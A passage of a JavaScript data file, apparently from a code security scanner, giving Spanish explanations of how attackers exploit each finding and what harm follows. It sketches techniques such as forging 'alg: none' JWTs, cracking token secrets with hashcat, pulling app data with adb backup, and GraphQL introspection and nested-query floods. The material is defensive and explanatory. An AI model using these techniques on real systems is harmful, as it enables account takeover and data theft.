    impact: 'Un atacante podría adivinar los códigos de otras personas y hacerse con sus cuentas o saltarse códigos de verificación.',
  },
  'crypto-http': S_CLEAR,

  // Autenticación
  'auth-jwt-none': {
    attack: 'El atacante decodifica su propio token (Base64URL), cambia el contenido, por ejemplo «"role": "admin"» o el «sub» de otro usuario, pone «{"alg": "none"}» en la cabecera y elimina la firma, dejando el punto final: «cabecera.contenido.». La librería acepta el token sin comprobar nada. Variantes como «None» o «NONE» saltan algunos filtros.',
    impact: 'Un atacante podría entrar como cualquier usuario, incluido el administrador, sin necesidad de contraseña.',
  },
  'auth-jwt-noverify': {
    attack: 'El contenido de un JWT solo está codificado en Base64URL, no cifrado. El atacante decodifica su token, cambia el «sub», el rol o la fecha de caducidad («exp»), lo vuelve a codificar con cualquier firma y lo envía. Si la firma no se comprueba («verify=False», «verify_signature: False») o se ignora «exp», el servidor lo acepta.',
    impact: 'Un atacante podría hacerse pasar por otros usuarios o mantener el acceso de forma indefinida.',
  },
  'auth-jwt-decode-js': {
    attack: 'La función «jwt.decode()» de jsonwebtoken devuelve el contenido sin validar la firma. Si la autorización se basa en ese resultado, el atacante fabrica un token con «"role": "admin"» firmado con cualquier clave (o sin firma) y la aplicación lo trata como auténtico.',
    impact: 'Un usuario sin privilegios, o alguien sin cuenta, podría obtener permisos de administrador.',
  },
  'auth-jwt-weak-secret': {
    attack: 'Con HS256 la firma es un HMAC con la clave secreta, así que un solo token válido (el del propio atacante) basta para probar claves sin conexión: «hashcat -m 16500» o jwt_tool recorren diccionarios de secretos habituales («secret», «changeme») en segundos. Si la clave está en el código público, ni siquiera hace falta. Con ella se firman tokens con cualquier «sub» o rol.',
    impact: 'Un atacante podría hacerse pasar por cualquier usuario, incluido el administrador.',
  },
  'auth-default-creds': {
    attack: 'Hay listas públicas de credenciales por defecto por producto (SecLists, las bases de datos de los propios fabricantes), y escáneres como Nuclei o Hydra las prueban automáticamente contra miles de paneles de acceso al día. No hace falta ninguna técnica: el primer intento suele funcionar.',
    impact: 'Un atacante podría entrar como administrador en cuestión de segundos.',
  },

  // Integridad
  'int-pickle': S_DESER, 'int-yaml': S_DESER, 'int-php-unserialize': S_DESER, 'int-java-deser': S_DESER, 'int-node-serialize': S_DESER,
  'int-sri': {
    attack: 'Es un ataque a la cadena de suministro. Si el CDN o la cuenta del autor del paquete se ven comprometidos, el script se sustituye por uno con código añadido, como un skimmer de tarjetas al estilo Magecart. Sin Subresource Integrity, el navegador no compara el hash y lo ejecuta con el origen de tu web. Ya ha pasado a gran escala, como con polyfill.io en 2024.',
    impact: 'Si el archivo se sustituye por uno malicioso, se ejecutaría en el navegador de todos los visitantes y podría robar sus sesiones, sus contraseñas o los datos de sus tarjetas al pagar.',
  },
  'int-gha-unpinned': {
    attack: 'Una etiqueta de Git se puede mover a otro commit. Si alguien se hace con la cuenta del autor de la acción, o el autor actúa de mala fe, mueve «v1» a un commit con código malicioso y todos los flujos que la usan lo ejecutan en su siguiente ejecución, con acceso a sus secretos. Pasó en 2025 con tj-actions/changed-files, que volcó los secretos de miles de repositorios en sus registros.',
    impact: 'Se podrían robar los secretos del flujo o manipular lo que se publica.',
  },
  'int-gha-prt': {
    attack: 'Es el patrón conocido como «pwn request». El atacante abre una pull request desde un fork cambiando un archivo que el flujo ejecuta (un script de pruebas, el package.json con un postinstall, un Makefile). Como el flujo hace checkout de la cabeza de la PR y corre en el contexto del repositorio base, ese código se ejecuta con el GITHUB_TOKEN con permisos de escritura y con los secretos, y puede enviarlos fuera.',
    impact: 'Un atacante podría robar todos los secretos del repositorio, modificar el código o publicar versiones falsas.',
  },
  'docker-add-url': {
    attack: 'ADD con una URL descarga el archivo en cada construcción sin verificar su integridad. Si el servidor de origen se ve comprometido, el dominio caduca y lo registra otra persona, o la descarga va por HTTP y se intercepta, se entrega una versión manipulada que queda dentro de la imagen y se ejecuta en producción.',
    impact: 'Podría acabar código malicioso dentro de los contenedores que se ejecutan en producción.',
  },
  'docker-latest': {
    attack: 'No hace falta un atacante para que haya un problema: «latest» es una etiqueta móvil, así que cada construcción puede traer una base con cambios sin revisar. Si la imagen publicada se ve comprometida (por ejemplo, una cuenta de Docker Hub robada) o se usa una imagen con un nombre parecido (typosquatting), se hereda en la siguiente construcción. Fijar el digest (@sha256:…) es lo único que garantiza la misma imagen.',
    impact: 'Construcciones que no se pueden reproducir, y vulnerabilidades o fallos que aparecen de un día para otro sin haber cambiado nada.',
  },
  'docker-secret-env': {
    attack: 'Los valores de ENV quedan en la configuración de la imagen y los de ARG en el historial de sus capas, aunque después se borren. Con acceso a la imagen (un registro público, una copia filtrada o un nodo comprometido), «docker history --no-trunc» o «docker inspect» muestran el secreto en texto plano, y herramientas como dive revisan capa por capa.',
    impact: 'Quien descargue la imagen tendría acceso al servicio que protege ese secreto.',
  },

  // Registros y errores
  'log-sensitive': {
    attack: 'Los registros se copian a muchos sitios con controles más laxos que la base de datos: servicios de monitorización (Datadog, Sentry, CloudWatch), copias de seguridad, tickets de soporte o el portátil de quien depura. Un acceso a cualquiera de ellos, o un panel de logs expuesto (Kibana sin autenticación es un caso clásico), basta para buscar «password=» o «Bearer » y sacar credenciales en texto plano.',
    impact: 'Robo de credenciales y de datos personales, y posibles problemas legales por incumplir la normativa de protección de datos (RGPD) o de pagos con tarjeta (PCI DSS).',
  },
  'exc-empty-catch': {
    attack: 'Requisito: que el bloque vacío envuelva una comprobación. Si la validación de un token, de un permiso o de una firma lanza una excepción con un dato malformado (un token truncado, un tipo inesperado), el catch vacío la absorbe y la ejecución continúa por el camino de «todo correcto». El atacante prueba entradas extrañas hasta dar con la que provoca el error.',
    impact: 'Comprobaciones de seguridad que se saltan sin que nadie lo detecte, y ataques que no dejan rastro en los registros.',
  },
  'exc-bare-except': {
    attack: 'Un «except:» sin tipo captura cualquier excepción, incluidas las que no se esperaban (y hasta KeyboardInterrupt o SystemExit). Si la comprobación que protege lanza un error ante una entrada malformada, el programa continúa sin haberla hecho y sin dejar constancia, igual que un catch vacío.',
    impact: 'Comprobaciones que se saltan sin dejar rastro.',
  },
  'exc-stack-leak': {
    attack: 'Basta con provocar un error a propósito: un parámetro con un tipo inesperado, una comilla en un campo o una ruta que no existe. La página de error muestra la traza (archivos, líneas, versiones de las librerías), a veces la consulta SQL que ha fallado y, en algunos frameworks, las variables de entorno. Con las versiones se buscan fallos conocidos (CVE) y con las rutas se afinan otros ataques.',
    impact: S_DEBUG.impact,
  },

  // Móvil
  'mob-android-debuggable': {
    attack: 'Con «debuggable=true», «adb shell run-as <paquete>» da acceso a los archivos privados de la app sin root, y se puede adjuntar un depurador (JDWP) o Frida para leer la memoria, cambiar variables y saltarse comprobaciones como la de licencia o la de root. Solo hace falta el móvil con la depuración USB activada.',
    impact: 'Un atacante podría robar los datos y sesiones que guarda la app, o modificar su comportamiento, por ejemplo para saltarse un pago.',
  },
  'mob-android-backup': {
    attack: 'Con acceso físico breve a un móvil desbloqueado, «adb backup -f app.ab <paquete>» extrae los datos de la app sin root (en las versiones de Android que lo permiten), y se convierten a tar con herramientas como android-backup-extractor. Las copias en la nube del usuario también incluyen esos archivos. De ahí salen los tokens de sesión, las bases de datos SQLite y las preferencias.',
    impact: 'Un atacante podría usar la sesión del usuario en otro dispositivo o leer los datos que guarda la app.',
  },
  'mob-android-cleartext': S_CLEAR,
  'mob-android-provider-exported': {
    attack: 'Requisito: una app maliciosa instalada en el mismo móvil, sin ningún permiso especial. Consulta el provider con su URI («content://<authority>/…») mediante un ContentResolver, o desde adb con «content query --uri …». Si el provider construye consultas SQL con los parámetros, además es vulnerable a inyección SQL. Drozer automatiza la búsqueda de providers expuestos.',
    impact: 'Otras apps instaladas en el móvil de los usuarios podrían leer o modificar los datos de esta app.',
  },
  'mob-webview-js-bridge': {
    attack: 'Requisito: que la WebView cargue contenido que no controlas (un anuncio, un enlace externo, una página por HTTP modificada en el camino o un XSS en tu propia web). Ese JavaScript llama directamente a los métodos expuestos, por ejemplo «window.Android.getToken()». En Android anterior a 4.2 (API 17), además, cualquier método público era accesible por reflexión y permitía ejecutar código.',
    impact: 'Una web podría obtener datos de la app, como la sesión del usuario, o actuar en su nombre.',
  },
  'mob-webview-file-access': {
    attack: 'Con setAllowFileAccessFromFileURLs o setAllowUniversalAccessFromFileURLs, una página cargada desde «file://» puede leer otros archivos con XMLHttpRequest y enviarlos fuera. Requisito: que la app abra un HTML controlado por el atacante (un archivo descargado o un intent de otra app). Ese HTML lee «file:///data/data/<paquete>/shared_prefs/…» o las bases de datos y las manda a su servidor.',
    impact: 'Un atacante podría robar las bases de datos, sesiones y preferencias que la app guarda en el móvil.',
  },
  'mob-world-readable': {
    attack: 'Requisito: una app maliciosa en el mismo móvil, sin permisos especiales. Lee directamente la ruta del archivo («/data/data/<paquete>/shared_prefs/…»), o la modifica si es escribible para inyectar valores que tu app dará por buenos. Estos modos están obsoletos desde Android 4.2 y lanzan SecurityException a partir de Android 7.',
    impact: 'Otras apps instaladas podrían leer o modificar los datos de esta app.',
  },
  'mob-ssl-error-proceed': S_TLS_OFF,
  'mob-trust-all-certs': S_TLS_OFF,
  'mob-ios-ats': S_CLEAR,
  'mob-insecure-storage': {
    attack: 'Estos almacenamientos son archivos en claro dentro del sandbox de la app (XML en SharedPreferences, plist en UserDefaults, SQLite o archivos en AsyncStorage). Se leen en un móvil con root o jailbreak, desde una copia de seguridad sin cifrar o con un análisis forense del dispositivo. El token copiado funciona en otro dispositivo mientras no caduque.',
    impact: 'Un atacante podría robar la sesión o las credenciales de los usuarios y entrar en sus cuentas desde otro dispositivo.',
  },
  'mob-ios-keychain-always': {
    attack: 'Con la clase «Always», los elementos del Keychain no se cifran con la clave derivada del código de desbloqueo, así que están disponibles con el dispositivo bloqueado. Con el móvil robado o perdido, herramientas forenses o de jailbreak (como keychain-dumper) los extraen sin conocer el código.',
    impact: 'Quien se haga con el móvil podría robar las contraseñas y sesiones que guarda la app.',
  },
  'mob-no-obfuscation': {
    attack: 'Se descarga el APK (de la tienda o de webs de espejo), se descompila con jadx o apktool y se obtiene un código casi idéntico al original, con los nombres de clases y métodos intactos. Así se localizan en minutos las URL del servidor, claves de API, la lógica de pagos o las comprobaciones de root, se modifican y se vuelve a firmar la app para distribuirla. La ofuscación no lo impide, pero lo hace mucho más lento.',
    impact: 'Copias piratas o manipuladas de la app, y más facilidad para encontrar fallos o claves en su interior.',
  },

  // API
  'api-mass-assign-js': S_MASS, 'api-mass-assign-rails': S_MASS, 'api-mass-assign-php': S_MASS,
  'api-serializer-all-fields': { attack: S_MASS.attack, impact: `${S_MASS.impact} Además, tu API podría devolver campos internos, como el hash de la contraseña o los permisos de cada usuario.` },
  'api-unbounded-limit': {
    attack: 'El atacante envía «?limit=10000000» (o pageSize, per_page…) y repite la petición en paralelo. La base de datos lee y ordena millones de filas, y el servidor intenta serializarlas en memoria hasta agotarla. Es una denegación de servicio que no necesita una red de bots, y de paso sirve para extraer toda la tabla en pocas peticiones (scraping).',
    impact: 'El servicio podría caerse o volverse muy lento para todos, y el coste de infraestructura dispararse. También facilita descargar todos los datos en unas pocas peticiones.',
  },
  'api-graphql-introspection': {
    attack: 'Una sola consulta «{ __schema { types { name fields { name } } } }» devuelve el esquema completo, incluidas mutaciones de administración o campos que la interfaz no usa. Herramientas como GraphQL Voyager lo dibujan e InQL o graphw00f generan automáticamente las consultas para probar cada operación.',
    impact: 'Un atacante descubriría funciones ocultas o sensibles mucho más rápido.',
  },
  'api-graphql-no-limits': {
    attack: 'GraphQL permite anidar relaciones: «{ user { friends { friends { friends { … } } } } }». Sin límites de profundidad ni de coste, una consulta de pocos kilobytes multiplica los resultados en cada nivel y obliga al servidor a resolver millones de nodos. Con alias («a1: user(…) a2: user(…)…») o el batching de varias consultas en una petición se amplifica aún más, y se saltan los límites por número de peticiones.',
    impact: 'Un atacante podría dejar el servicio sin respuesta con muy poco esfuerzo.',
  },
  'api-admin-no-auth': {
    attack: 'Las rutas de administración tienen nombres previsibles (/admin, /api/admin, /internal, /manage), y herramientas como ffuf o gobuster los prueban con diccionarios en segundos; también aparecen en el JavaScript del frontend. Si la ruta no exige autenticación ni rol (CWE-306), responde a una petición anónima igual que al administrador.',
    impact: 'Cualquiera podría usar las funciones de administración: ver o borrar usuarios, exportar datos o cambiar la configuración.',
  },
  'api-bola-js': S_BOLA, 'api-bola-py': S_BOLA,

  // Archivos que no deberían estar
  'file-env': { attack: S_FILE, impact: 'Quien lo abra tendría acceso a todo lo que protegen esas claves: la base de datos, los servicios de pago, el correo o la nube.' },
  'file-key': { attack: S_FILE, impact: 'Si es una clave real, permitiría hacerse pasar por el servidor, entrar en máquinas por SSH o firmar en nombre de su propietario.' },
  'file-credentials': { attack: S_FILE, impact: 'Quien lo abra tendría acceso a los servicios cuyas credenciales están en el archivo.' },
  'file-db': { attack: S_FILE, impact: 'Si contiene datos reales, quedarían expuestos datos personales o contraseñas de los usuarios. En ese caso, además, podría ser obligatorio notificar la filtración según el RGPD.' },

  // Proyecto
  'repo-no-security-md': {
    attack: 'No es un ataque en sí. Quien encuentra un fallo busca un canal de divulgación responsable (SECURITY.md, security.txt o los avisos privados de GitHub). Si no lo hay, lo habitual es que lo comunique en una issue pública, donde cualquiera lo lee antes de que exista un arreglo, o que no lo comunique.',
    impact: 'Quien encuentre un fallo podría no saber a quién comunicarlo y publicarlo antes de que haya tiempo de corregirlo.',
  },
  'repo-no-dep-updates': {
    attack: 'Tras publicarse un aviso (CVE o GHSA) suelen aparecer pruebas de concepto en días, y escáneres que buscan las versiones afectadas por su huella (cabeceras, rutas, archivos estáticos). El intervalo entre el aviso y la actualización es la ventana de ataque, y sin avisos automáticos esa ventana depende de que alguien revise las dependencias a mano.',
    impact: 'Fallos conocidos, y fáciles de aprovechar, podrían quedarse sin corregir durante meses.',
  },
  'repo-no-lockfile': {
    attack: 'Sin lockfile, cada «npm install» resuelve los rangos (^1.2.0) a la versión más reciente publicada, también en las dependencias indirectas. Si alguien publica una versión maliciosa de cualquiera de ellas (tras robar la cuenta del autor, como pasó con event-stream o ua-parser-js), la siguiente instalación la incluye, y sus scripts postinstall se ejecutan con las variables de entorno de la máquina o del CI.',
    impact: 'Podría acabar código malicioso en la aplicación o en el sistema de integración, con acceso a las claves del entorno. Además, cada máquina puede terminar con versiones distintas y es difícil saber qué hay instalado.',
  },
  'deps-wildcard': {
    attack: 'Las dependencias con «*», «latest» o una URL de Git sin un commit fijo se resuelven a lo que haya publicado en el momento de instalar. Quien controle el paquete o el repositorio (su autor, alguien que robe su cuenta o quien registre un dominio caducado) puede publicar código nuevo y se instalará sin ningún cambio en tu repositorio.',
    impact: 'Podría acabar código malicioso en la aplicación sin que nadie lo haya revisado.',
  },
  'deps-unpinned-py': {
    attack: 'Sin «==» (o un archivo de bloqueo con hashes), pip resuelve cada dependencia a la versión más reciente compatible, así que una versión con un fallo o manipulada se instala en cuanto se publica. Además, los escáneres como RepoShield o pip-audit no pueden saber qué versión se usará, así que no pueden avisar de vulnerabilidades conocidas.',
    impact: 'Cada máquina podría instalar versiones distintas, y una vulnerable podría pasar desapercibida.',
  },
  'docker-root': {
    attack: 'Tras ejecutar código en la aplicación (por cualquier otro fallo), el atacante ya es root dentro del contenedor: puede instalar herramientas, leer todos los secretos montados y modificar la aplicación. Si además hay volúmenes del host montados, el socket de Docker (/var/run/docker.sock) o una vulnerabilidad del runtime (como CVE-2019-5736 en runc), ser root facilita escapar al servidor.',
    impact: 'Un fallo menor en la aplicación se convertiría en el control total del contenedor y, en algunos casos, del servidor.',
  },
  'repo-no-helmet': {
    attack: 'Cada cabecera que falta deja una técnica disponible. Sin Content-Security-Policy, un XSS ejecuta cualquier script y lo envía a cualquier dominio; sin X-Frame-Options o frame-ancestors, otra web carga la tuya en un iframe transparente para que el usuario pulse donde no ve (clickjacking); sin Strict-Transport-Security, la primera visita por HTTP permite rebajar la conexión (SSL stripping).',
    impact: 'No es un fallo en sí mismo, pero aumenta mucho el impacto de otros, como un XSS o el robo de sesiones.',
  },
  'repo-no-rate-limit': {
    attack: 'Con credential stuffing, el atacante prueba combinaciones de email y contraseña filtradas en otras webs (hay listas con miles de millones), aprovechando que mucha gente las reutiliza; con fuerza bruta, prueba contraseñas habituales contra cuentas concretas. Herramientas como Hydra u OpenBullet hacen miles de intentos por minuto, repartidos entre proxies para esquivar bloqueos por IP.',
    impact: 'Un atacante podría hacerse con cuentas de usuarios a gran escala, y los intentos podrían sobrecargar el servidor.',
  },
  'repo-no-gitignore': {
    attack: 'No es un ataque en sí, sino lo que lo facilita: un «git add .» sube el .env, claves privadas o bases de datos locales. Después, herramientas como trufflehog o gitleaks, y los bots que vigilan GitHub, los encuentran en el repositorio o en su historial.',
    impact: 'Contraseñas, claves o datos de los usuarios podrían quedar a la vista de cualquiera con acceso al repositorio, sin que nadie lo haya hecho a propósito.',
  },

  // Librerías
  'dep-vulnerable': {
    attack: 'Cada aviso (CVE o GHSA) indica las versiones afectadas y muchas veces enlaza a una prueba de concepto. El atacante no necesita conocer tu código: identifica la librería y su versión por su huella (cabeceras, nombres de archivos estáticos, mensajes de error, el package.json expuesto) y lanza el exploit publicado. Que el fallo sea explotable depende de que tu aplicación use la parte afectada de la librería.',
    impact: 'Depende del fallo concreto: desde que la aplicación se caiga hasta que un atacante ejecute código en el servidor o robe datos. La gravedad y el detalle de cada fallo publicado indican qué corregir primero.',
  },

  // Web publicada
  'web-no-https': S_CLEAR, 'web-mixed': S_CLEAR, 'web-form-http': S_CLEAR,
  'web-csp-unknown': {
    attack: 'Content-Security-Policy indica al navegador desde qué orígenes puede cargar y ejecutar scripts. Sin ella, un XSS puede ejecutar scripts en línea, cargar código de cualquier dominio y enviar los datos robados a donde quiera. Con una política estricta (script-src con nonces o hashes, sin «unsafe-inline»), el mismo XSS queda bloqueado o muy limitado.',
    impact: 'Si la web tuviera un fallo de XSS, tendría todo su impacto: robo de sesiones y acciones en nombre de los usuarios.',
  },
};

// ───── Versión sencilla del ataque ─────
// Lo que se lee primero en «¿Cómo lo aprovecharía un atacante?», para quien no sabe programar: una o dos
// frases, sin código, sin siglas y sin nombres de herramientas. La historia de STORY queda debajo,
// plegada, como detalle técnico.
const PLAIN_GROUPS = [
  [['secret-aws', 'secret-github', 'secret-stripe', 'secret-ai', 'secret-slack', 'secret-private-key', 'secret-db-url', 'secret-hardcoded', 'secret-entropy'],
    'Hay programas que leen sin descanso lo que se publica en GitHub y reconocen las claves en cuanto aparecen. Una clave publicada suele empezar a utilizarse en cuestión de minutos, y borrarla después no basta: sigue en el historial.'],
  [['secret-google'], 'Esta clave suele viajar dentro de la web o de la app, así que cualquiera puede copiarla de ahí. Si no tiene límites, funciona igual desde la web de otra persona, y el gasto corre a cargo de la cuenta del proyecto.'],
  [['secret-jwt'], 'Este código funciona como una llave de acceso: quien lo tenga entra como ese usuario, sin necesidad de su contraseña. Basta con copiarlo del archivo y utilizarlo.'],
  [['inj-eval', 'inj-new-function'], 'El atacante escribe instrucciones en lugar de un texto normal, y la aplicación las obedece: en el servidor, para leer o borrar datos; en el navegador, para robar la sesión de quien visita la página.'],
  [['inj-sql-template', 'inj-sql-concat', 'inj-sql-python', 'inj-sql-php', 'inj-sql-php-concat', 'inj-sql-php-interp'],
    'En lugar de un dato normal, el atacante escribe un fragmento de consulta en el formulario o en la dirección, y la base de datos le devuelve lo que pide: otras tablas, todos los usuarios o un acceso sin contraseña.'],
  [['inj-cmd-js', 'inj-cmd-py-shell', 'inj-cmd-py-os', 'inj-cmd-php', 'inj-cmd-php-var', 'inj-cmd-java', 'inj-cmd-go'],
    'El atacante añade una orden propia al final del dato, y el servidor la ejecuta también, como si formara parte del programa.'],
  [['inj-nosql'], 'En lugar de una contraseña, el atacante envía una condición del tipo «cualquier contraseña vale». Si el código pasa lo que recibe tal cual a la base de datos, la condición se cumple y entra sin conocer la contraseña.'],
  [['inj-regex-user'], 'Hay textos que hacen que esta búsqueda tarde muchísimo en terminar. Basta con enviar unos pocos para que el servidor quede ocupado y deje de responder al resto de usuarios.'],
  [['inj-gha-script'], 'Basta con abrir una incidencia o una propuesta de cambios con un título preparado para que GitHub ejecute lo que el atacante quiera, con los permisos del repositorio.'],
  [['xss-php-interp', 'xss-php-echo', 'xss-innerhtml', 'xss-insertadjacent', 'xss-react', 'xss-vue', 'xss-document-write', 'xss-angular-bypass', 'xss-template-safe', 'xss-ruby'],
    'El atacante escribe un pequeño programa en lugar de un texto normal, por ejemplo en un comentario, en su nombre de usuario o en un enlace. Ese programa se ejecuta en el navegador de quien vea la página, con su sesión iniciada.'],
  [['ac-path-traversal-js', 'ac-path-traversal-py'],
    'Cambiando el nombre del archivo en la petición, el atacante sale de la carpeta prevista y pide otros archivos del servidor, como el que guarda las contraseñas de la base de datos.'],
  [['ac-php-include', 'ac-php-include-var'],
    'Cambiando el nombre del archivo en la petición, el atacante consigue que la web cargue otro archivo del servidor. Si logra cargar uno con código suyo, como una imagen subida, la web lo ejecuta.'],
  [['ac-ssrf'], 'El atacante indica una dirección interna, de las que solo son accesibles desde dentro, y el servidor le devuelve lo que hay allí, por ejemplo las claves de la cuenta en la nube.'],
  [['ac-open-redirect'], 'El atacante envía un enlace que empieza por la dirección de la web legítima, así que parece de confianza, pero al abrirlo lleva a una copia falsa. Allí la víctima introduce su contraseña creyendo que está en la web original.'],
  [['ac-csrf-disabled'], 'Mientras el usuario tiene la sesión iniciada, una web maliciosa hace que su navegador envíe peticiones a la aplicación sin que lo note. La aplicación cree que las hace el usuario: cambiar su correo, su contraseña o realizar un pago.'],
  [['ac-firebase-open'], 'Los datos para conectarse a la base de datos están a la vista en la web o en la app, como es habitual. Pero con estas reglas la base de datos permite leer y escribir a cualquiera, así que basta con conectarse para llevarse o modificarlo todo.'],
  [['ac-public-bucket'], 'El nombre del almacén de archivos suele poder adivinarse o aparece en la web. Si está abierto, cualquiera puede listar y descargar su contenido, como copias de seguridad o documentos de los usuarios.'],
  [['ac-chmod-777'], 'Cualquier usuario de la máquina puede modificar estos archivos. Quien consiga entrar con una cuenta sin privilegios puede alterarlos para que, cuando los use un programa con más permisos, se ejecute lo que quiera.'],
  [['ac-gha-permissions'], 'Los flujos automáticos del repositorio tienen permiso para modificarlo todo. Si cualquier paso del flujo falla o es engañado, quien lo controle puede subir código, publicar versiones o cambiar la configuración.'],
  [['cfg-cors-any', 'cfg-cors-default'], 'Normalmente, el navegador no permite que una web lea lo que responde otra. Esta configuración elimina esa protección: cualquier web que visiten los usuarios podría leer los datos que el servidor les devuelve.'],
  [['cfg-flask-debug'], 'El modo debug deja abierta una consola desde la que se ejecutan órdenes en el servidor. Si es accesible desde Internet, quien la encuentre puede llegar a controlar la máquina.'],
  [['cfg-debug-true', 'cfg-php-errors', 'exc-stack-leak'], 'Basta con provocar un error a propósito, por ejemplo escribiendo algo inesperado en un formulario. La página de error muestra cómo está construida la aplicación y, a veces, datos privados, lo que facilita otros ataques.'],
  [['cfg-allowed-hosts'], 'El atacante solicita recuperar la contraseña de otra persona, pero engaña a la web para que el enlace del correo apunte a su propio servidor. Si la víctima lo abre, el atacante recibe el código y cambia la contraseña.'],
  [['cfg-cookie-insecure'], 'Sin estas protecciones, la cookie puede robarse desde la propia página, viajar sin cifrar o enviarse desde otras webs, y quien la consiga entra como ese usuario.'],
  [['cfg-dir-listing'], 'Hay programas que prueban nombres habituales de carpetas y descargan todo lo que encuentran, como copias de seguridad olvidadas.'],
  [['cfg-docker-privileged'], 'Un contenedor sirve para aislar la aplicación del resto de la máquina. Con esta opción ese aislamiento desaparece: quien consiga entrar en la aplicación tiene, en la práctica, el control del servidor entero.'],
  [['cfg-open-ssh'], 'Hay programas que recorren todo Internet buscando puntos de acceso abiertos como este. En cuanto lo encuentran, prueban contraseñas habituales o fallos conocidos, de forma continua.'],
  [['crypto-tls-off', 'mob-ssl-error-proceed', 'mob-trust-all-certs'], 'Un atacante en la misma red, por ejemplo una wifi pública, se hace pasar por el servidor y lee o modifica todo lo que se envía, contraseñas incluidas.'],
  [['crypto-http', 'mob-android-cleartext', 'mob-ios-ats', 'web-no-https', 'web-mixed', 'web-form-http'],
    'Cualquiera en la misma red, como una wifi pública, puede leer o modificar los datos por el camino: contraseñas, sesiones o el contenido de la página.'],
  [['crypto-weak-hash'], 'Si se filtra la tabla de usuarios, este método es tan rápido de probar que un ordenador normal descubre la mayoría de las contraseñas en poco tiempo.'],
  [['crypto-weak-cipher'], 'Con un ordenador al alcance de cualquiera se puede romper este cifrado, y lo protegido con él puede leerse como si no lo estuviera.'],
  [['crypto-weak-random'], 'Si estos números se usan para códigos de recuperación o sesiones, quien vea unos pocos puede adivinar los siguientes y entrar en otras cuentas.'],
  [['auth-jwt-none', 'auth-jwt-noverify', 'auth-jwt-decode-js'], 'El atacante toma su propio token, cambia su nombre por el de otro usuario o se asigna el rol de administrador, y la aplicación lo acepta.'],
  [['auth-jwt-weak-secret'], 'La clave que protege los tokens es fácil de adivinar. Con un solo token, el atacante puede probar millones de claves en su ordenador y, cuando acierte, fabricar tokens de cualquier usuario.'],
  [['auth-default-creds'], 'Es lo primero que prueba cualquiera que intente entrar, y suele funcionar.'],
  [['int-pickle', 'int-yaml', 'int-php-unserialize', 'int-java-deser', 'int-node-serialize'],
    'El atacante prepara unos datos que, al leerse, ejecutan lo que quiera en el servidor.'],
  [['int-sri'], 'Si alguien modifica ese archivo en el servidor de origen, la web empieza a ejecutar su versión en el navegador de todos los visitantes.'],
  [['int-gha-unpinned'], 'Si alguien cambia esa etiqueta para que apunte a una versión maliciosa, esta se ejecuta en el repositorio la próxima vez que se lance el flujo.'],
  [['int-gha-prt'], 'Cualquiera puede proponer cambios al repositorio. Este flujo ejecuta el código de esas propuestas con los permisos y claves del proyecto, así que basta con proponer un cambio preparado.'],
  [['docker-add-url'], 'Si alguien modifica el archivo en su origen, la imagen incluirá esa versión sin que nadie lo detecte.'],
  [['docker-latest'], 'La base puede cambiar sin previo aviso, con errores nuevos o, si alguien la ha manipulado, con código malicioso.'],
  [['docker-secret-env'], 'Las claves definidas así quedan guardadas dentro de la imagen, aunque se borren después. Cualquiera que pueda descargar la imagen puede leerlas con una orden sencilla.'],
  [['log-sensitive'], 'Una contraseña o un token escrito en los registros lo puede ver cualquiera con acceso a ellos, en cualquiera de los sistemas a los que se copian.'],
  [['exc-empty-catch', 'exc-bare-except'], 'Si lo que falla es una comprobación, como la de un permiso, un atacante puede provocar ese fallo a propósito y saltársela.'],
  [['mob-android-debuggable'], 'Con el móvil y un cable, cualquiera puede acceder a los datos privados de la app y cambiar su comportamiento mientras funciona.'],
  [['mob-android-backup'], 'Con el móvil desbloqueado unos minutos y un cable, alguien puede extraer una copia de todos los datos de la app, como sesiones y mensajes, sin dejar rastro.'],
  [['mob-android-provider-exported'], 'Una app maliciosa instalada en el mismo teléfono puede solicitar esos datos sin ningún permiso especial.'],
  [['mob-webview-js-bridge'], 'Si la app muestra una página ajena, por ejemplo un anuncio, esa página puede usar las funciones internas de la app, como leer el token del usuario.'],
  [['mob-webview-file-access'], 'Si alguien consigue que la app abra una página suya, esa página puede leer los archivos privados de la app y enviarlos fuera.'],
  [['mob-world-readable'], 'Una app maliciosa instalada en el mismo teléfono puede leer o modificar este archivo sin necesidad de ningún permiso.'],
  [['mob-insecure-storage'], 'Quien tenga acceso al móvil, a una copia de seguridad o a un móvil modificado puede leer el token o la contraseña directamente.'],
  [['mob-ios-keychain-always'], 'Si alguien se hace con el teléfono, no necesita el código de desbloqueo para llegar a estos datos.'],
  [['mob-no-obfuscation'], 'Cualquiera puede descargar la app y convertirla de nuevo en un código casi igual al original. Así ve cómo funciona por dentro, busca fallos y encuentra las claves que contenga.'],
  [['api-mass-assign-js', 'api-mass-assign-rails', 'api-mass-assign-php', 'api-serializer-all-fields'],
    'Al guardar un formulario, como el del perfil, el atacante añade un campo que el formulario no tiene, como «es administrador», y se guarda también.'],
  [['api-unbounded-limit'], 'El atacante pide de golpe millones de resultados en lugar de unos pocos. Repitiéndolo unas cuantas veces, el servidor se satura y deja de responder.'],
  [['api-graphql-introspection'], 'Con una sola consulta, el atacante obtiene la lista de todo lo que ofrece el servidor, incluidas las partes internas o de administración. Es como dejar a la vista el plano de un edificio con todas sus puertas.'],
  [['api-graphql-no-limits'], 'El atacante escribe una sola petición que pide datos dentro de datos, una y otra vez. Una petición así basta para dejar el servidor sin recursos.'],
  [['api-admin-no-auth'], 'Las páginas de administración tienen nombres fáciles de adivinar. Si no se comprueba quién entra, cualquiera que pruebe esos nombres puede usarlas.'],
  [['api-bola-js', 'api-bola-py'], 'El atacante cambia el número de su pedido por el siguiente y, como no se comprueba a quién pertenece, ve los de otros usuarios, uno tras otro.'],
  [['file-env', 'file-key', 'file-credentials', 'file-db'], 'No hace falta ningún conocimiento especial: basta con abrir el archivo. Y aunque se borre, sigue en el historial de Git, donde hay programas que lo buscan.'],
  [['repo-no-security-md'], 'No es un ataque en sí. Si alguien encuentra un fallo y no sabe cómo comunicarlo en privado, puede publicarlo directamente o no decir nada, y un atacante podría conocerlo antes que el equipo.'],
  [['repo-no-dep-updates', 'dep-vulnerable'], 'Los fallos de las librerías se publican junto con las versiones afectadas. Hay atacantes que buscan proyectos que siguen usando esas versiones para aprovechar el fallo ya conocido.'],
  [['repo-no-lockfile', 'deps-wildcard', 'deps-unpinned-py'], 'Cada instalación descarga las versiones más recientes de las librerías, sean cuales sean. Si una de ellas se publica con un fallo o con código malicioso, entra en el proyecto sin que nadie la revise.'],
  [['docker-root'], 'Si un atacante consigue entrar por otro fallo, tiene todos los permisos dentro del contenedor y le resulta más fácil saltar a la máquina.'],
